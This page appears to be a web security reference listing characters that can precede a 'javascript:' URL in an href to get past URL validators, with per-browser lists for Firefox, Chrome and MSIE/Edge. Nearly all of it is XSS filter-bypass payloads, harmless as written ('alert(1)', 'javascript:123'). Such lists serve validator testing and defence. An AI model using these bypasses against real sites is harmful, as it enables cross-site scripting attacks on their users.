Often, webservers and clients validate URLs to avoid permitting JavaScript-, Data- and non-HTTP-URIs. For example, a webserver might check if a user-submitted URL starts with the string "javascript:" and raise a validation error if it does so.

This page lists characters that can be placed before a protocol handler to slightly obfuscate it and potentially trick the validator.

**Example:**
```html
This might be detected and prohibited by a validator
<a href="javascript:alert(1)">CLICK</a> 

This however might slip through. We want to know what else does.
<a href="
javascript:alert(1)">CLICK</a> 
```

Firefox
===
If the HTML is reflected directly from the server and not modified, the following characters will work:
```html
<a href="    javascript:123">&amp;#9;</a>
<a href="
javascript:123">&amp;#10;</a>
<a style="display:none" href="
javascript:123">&amp;#13;</a>
<a href=" javascript:123">&amp;#32;</a>
```

Chrome
===
If the HTML is reflected directly from the server and not modified, the following characters will work:
```html
<a href="javascript:123">&amp;#1;</a>
<a href="javascript:123">&amp;#2;</a>
<a href="javascript:123">&amp;#3;</a>
<a href="javascript:123">&amp;#4;</a>
<a href="javascript:123">&amp;#5;</a>
<a href="javascript:123">&amp;#6;</a>
<a href="javascript:123">&amp;#7;</a>
<a href="javascript:123">&amp;#8;</a>
<a href="    javascript:123">&amp;#9;</a>
<a href="
javascript:123">&amp;#10;</a>
<a href="javascript:123">&amp;#11;</a>
<a href="javascript:123">&amp;#12;</a>
<a href="
javascript:123">&amp;#13;</a>
<a href="javascript:123">&amp;#14;</a>
<a href="javascript:123">&amp;#15;</a>
<a href="javascript:123">&amp;#16;</a>
<a href="javascript:123">&amp;#17;</a>
<a href="javascript:123">&amp;#18;</a>
<a href="javascript:123">&amp;#19;</a>
<a href="javascript:123">&amp;#20;</a>
<a href="javascript:123">&amp;#21;</a>
<a href="javascript:123">&amp;#22;</a>
<a href="javascript:123">&amp;#23;</a>
<a href="javascript:123">&amp;#24;</a>
<a href="javascript:123">&amp;#25;</a>
<a href="javascript:123">&amp;#26;</a>
<a href="javascript:123">&amp;#27;</a>
<a href="javascript:123">&amp;#28;</a>
<a href="javascript:123">&amp;#29;</a>
<a href="javascript:123">&amp;#30;</a>
<a href="javascript:123">&amp;#31;</a>
<a href="javascript:123">&amp;#32;</a>
```

MSIE / Edge
===
If the HTML is reflected directly from the server and not modified, the following characters will work:
```html
<a href="javascript:123">&amp;#1;</a>
<a href="javascript:123">&amp;#2;</a>
<a href="javascript:123">&amp;#3;</a>
<a href="javascript:123">&amp;#4;</a>
<a href="javascript:123">&amp;#5;</a>
<a href="javascript:123">&amp;#6;</a>
<a href="javascript:123">&amp;#7;</a>
<a href="javascript:123">&amp;#8;</a>
<a href="    javascript:123">&amp;#9;</a>
<a href="
javascript:123">&amp;#10;</a>
<a href="javascript:123">&amp;#11;</a>
<a href="javascript:123">&amp;#12;</a>
<a href="
javascript:123">&amp;#13;</a>
<a href="javascript:123">&amp;#14;</a>
<a href="javascript:123">&amp;#15;</a>
<a href="javascript:123">&amp;#16;</a>
<a href="javascript:123">&amp;#17;</a>
<a href="javascript:123">&amp;#18;</a>
<a href="javascript:123">&amp;#19;</a>
<a href="javascript:123">&amp;#20;</a>
<a href="javascript:123">&amp;#21;</a>
<a href="javascript:123">&amp;#22;</a>
<a href="javascript:123">&amp;#23;</a>
<a href="javascript:123">&amp;#24;</a>
<a href="javascript:123">&amp;#25;</a>
<a href="javascript:123">&amp;#26;</a>
<a href="javascript:123">&amp;#27;</a>
<a href="javascript:123">&amp;#28;</a>
<a href="javascript:123">&amp;#29;</a>
<a href="javascript:123">&amp;#30;</a>
<a href="javascript:123">&amp;#31;</a>
<a href="javascript:123">&amp;#32;</a>
```